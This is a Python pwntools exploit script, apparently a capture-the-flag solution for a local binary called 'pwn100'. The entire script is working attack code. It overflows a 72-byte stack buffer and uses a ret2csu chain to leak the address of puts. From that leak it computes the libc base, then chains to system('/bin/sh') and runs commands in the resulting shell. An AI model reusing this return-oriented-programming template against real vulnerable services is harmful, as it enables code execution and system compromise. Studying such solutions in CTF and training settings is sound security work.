#!/usr/bin/env python3
from pwn import *

context(arch="amd64", os="linux", log_level="info")

POP_CSU = 0x40075A
CALL_CSU = 0x400740
POP_RDI = 0x400763
PUTS_GOT = 0x601018
MAIN = 0x4006B8
OFFSET = 72

libc = ELF("/lib/x86_64-linux-gnu/libc.so.6", checksec=False)

payload = b"A" * OFFSET
payload += p64(POP_CSU)
payload += p64(0) + p64(1) + p64(PUTS_GOT) + p64(0) + p64(0) + p64(PUTS_GOT)
payload += p64(CALL_CSU)
payload += p64(0)
payload += p64(0) * 6
payload += p64(MAIN)
assert len(payload) == 200, len(payload)

p = process("./pwn100")
p.send(payload)
p.recvuntil(b"bye~")
p.recvline()
line = p.recvuntil(b"\n")
leak = u64(line[:-1].ljust(8, b"\x00"))
libc_base = leak - libc.symbols["puts"]
log.info("puts leak = %#x", leak)
log.info("libc base = %#x", libc_base)

payload2 = b"A" * OFFSET
payload2 += p64(0x4004E1)
payload2 += p64(POP_RDI) + p64(libc_base + next(libc.search(b"/bin/sh")))
payload2 += p64(libc_base + libc.symbols["system"])
payload2 = payload2.ljust(200, b"A")
p.send(payload2)
p.sendline(b"echo PWN100_OK; id; exit")
print(p.recvall(timeout=3).decode(errors="replace"))
